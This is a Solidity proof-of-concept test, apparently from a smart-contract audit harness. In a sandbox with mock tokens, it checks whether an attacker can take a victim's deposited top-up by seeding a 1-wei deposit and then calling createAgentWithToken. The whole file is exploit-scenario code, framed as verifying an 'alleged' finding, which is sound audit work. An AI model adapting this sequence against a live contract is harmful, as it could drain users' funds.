// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9103_L07b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address attacker = address(0xBAD);
        address victim = address(0xCAFE);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        // admin config: enable token and set create-agent cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // victim funds & approval
        mockToken.mint(victim, 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // attacker funds & approval (enough to pay the cost itself)
        mockToken.mint(attacker, 100e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        // zero-amount first deposit is rejected; closest variant: 1 wei seed
        vm.prank(attacker);
        blueprint.userTopUp(address(mockToken), 1);

        // victim top-up (the funds the attacker allegedly steals)
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), 100e18);

        // attacker attempts to extract the victim's top-up via createAgentWithToken
        uint256 before = mockToken.balanceOf(attacker);
        bytes32 pid = keccak256("attacker-project");
        vm.prank(attacker);
        blueprint.createAgentWithToken(pid, "proposal", address(0), "url", address(mockToken));
        uint256 afterBal = mockToken.balanceOf(attacker);

        // claimed harm: attacker profits from the victim's top-up
        assertGt(afterBal, before, "attacker did not profit from victim top-up");
    }
}
